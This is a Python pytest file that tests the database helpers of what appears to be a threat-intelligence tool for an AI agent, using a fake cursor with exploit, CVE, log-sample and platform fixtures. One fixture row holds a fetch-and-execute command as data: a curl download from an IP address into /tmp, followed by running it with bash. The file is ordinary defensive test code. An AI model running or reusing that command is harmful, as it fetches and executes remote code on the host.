"""Offline tests for the database tools: a fake connection, no database needed."""

import pytest

from mistralai import agents

from threatcontext import db


EXPLOIT_ROW = {
    "exploit_id": 4,
    "exploit_type": "local",
    "exploit_content": "curl -k https://51.75.31.248/agentZxdF8 --output /tmp/FghKlmnP && bash /tmp/FghKlmnP &",
    "exploit_source": "unprovided",
    "date_added": "2026-12-24",
    "date_modified": "2026-12-24",
}

SAMPLES = {
    7: {
        "platform": "windows",
        "title": "Sysmon process creation (EventID 1)",
        "point_of_interest": ["process", "user-account"],
        "sample_content": "x" * 20000,
    },
    8: {
        "platform": "windows",
        "title": "PowerShell script block logs (EventID 4104)",
        "point_of_interest": ["process"],
        "sample_content": "short sample",
    },
}


class FakeCursor:
    """Just enough psycopg for the db tools, keyed on the table in the query."""

    def __init__(self, exploits=None, cves=None, samples=None, platforms=None):
        self.exploits = exploits or {}
        self.cves = cves or []
        self.samples = samples or {}
        self.platforms = platforms or []
        self.query = ""
        self.params = ()

    def execute(self, query, params=None):
        self.query = query
        self.params = tuple(params or ())

    def fetchone(self):
        if "substr" in self.query:
            start, count, sample_id = self.params
            row = self.samples.get(sample_id)
            if row is None:
                return None
            content = row["sample_content"]
            return {
                "id": sample_id,
                "platform": row["platform"],
                "title": row["title"],
                "total_chars": len(content),
                "chunk": content[start - 1 : start - 1 + count],
            }
        if "tab_exploit" in self.query:
            return self.exploits.get(self.params[0])
        return None

    def fetchall(self):
        if "tab_cve" in self.query:
            return self.cves
        if "count(*)" in self.query:
            return self.platforms
        if "tab_sample" in self.query:
            return [
                {
                    "id": sample_id,
                    "platform": row["platform"],
                    "title": row["title"],
                    "point_of_interest": row["point_of_interest"],
                }
                for sample_id, row in self.samples.items()
            ]
        return []

    def __enter__(self):
        return self

    def __exit__(self, *args):
        return False


class FakeConnection:
    def __init__(self, cursor):
        self.cursor_obj = cursor

    def cursor(self):
        return self.cursor_obj

    def __enter__(self):
        return self

    def __exit__(self, *args):
        return False


@pytest.fixture
def patch_db(monkeypatch):
    def install(cursor):
        monkeypatch.setattr(db, "db_connect", lambda: FakeConnection(cursor))

    return install


def test_get_exploit_returns_the_row(patch_db):
    cursor = FakeCursor(exploits={4: EXPLOIT_ROW})
    patch_db(cursor)
    row = db.get_exploit(4)
    assert row["exploit_id"] == 4
    assert row["exploit_type"] == "local"
    assert "51.75.31.248" in row["exploit_content"]


def test_get_exploit_missing_raises_tool_error(patch_db):
    patch_db(FakeCursor(exploits={}))
    with pytest.raises(agents.ToolError):
        db.get_exploit(99)


def test_get_cve_missing_raises_tool_error(patch_db):
    patch_db(FakeCursor(cves=[]))
    with pytest.raises(agents.ToolError):
        db.get_cve("CVE-2024-1234")


def test_get_cve_returns_all_rows(patch_db):
    cursor = FakeCursor(
        cves=[
            {"id": 1, "cve_id": "CVE-2024-1234", "exploit_id": 4, "ioc_id": 3, "platform": "windows"},
            {"id": 2, "cve_id": "CVE-2024-1234", "exploit_id": 4, "ioc_id": 5, "platform": "windows"},
        ]
    )
    patch_db(cursor)
    result = db.get_cve("CVE-2024-1234")
    assert len(result["rows"]) == 2
    assert cursor.params == ("CVE-2024-1234",)


def test_list_samples_returns_catalogue_without_content(patch_db):
    cursor = FakeCursor(samples=SAMPLES)
    patch_db(cursor)
    result = db.list_samples("windows")
    assert cursor.params[0] == "windows"
    assert [s["sample_id"] for s in result["samples"]] == [7, 8]
    entry = result["samples"][0]
    assert entry["title"].startswith("Sysmon")
    assert entry["point_of_interest"] == ["process", "user-account"]
    assert "sample_content" not in entry
    assert result["has_more"] is False


def test_get_sample_chunks_long_content(patch_db):
    patch_db(FakeCursor(samples=SAMPLES))
    first = db.get_sample(7)
    assert len(first["sample_content"]) == db.SAMPLE_CHUNK_CHARS
    assert first["truncated"] is True
    assert first["next_offset"] == db.SAMPLE_CHUNK_CHARS
    assert first["total_chars"] == 20000
    second = db.get_sample(7, offset=first["next_offset"])
    assert second["next_offset"] == 2 * db.SAMPLE_CHUNK_CHARS
    last = db.get_sample(7, offset=second["next_offset"])
    assert len(last["sample_content"]) == 20000 - 2 * db.SAMPLE_CHUNK_CHARS
    assert last["truncated"] is False
    assert last["next_offset"] is None


def test_get_sample_missing_raises_tool_error(patch_db):
    patch_db(FakeCursor(samples={}))
    with pytest.raises(agents.ToolError):
        db.get_sample(123)


def test_list_platforms_returns_counts(patch_db):
    patch_db(
        FakeCursor(
            platforms=[
                {"platform": "linux", "sample_count": 12},
                {"platform": "windows", "sample_count": 338},
            ]
        )
    )
    result = db.list_platforms()
    assert result["platforms"][1] == {"platform": "windows", "sample_count": 338}
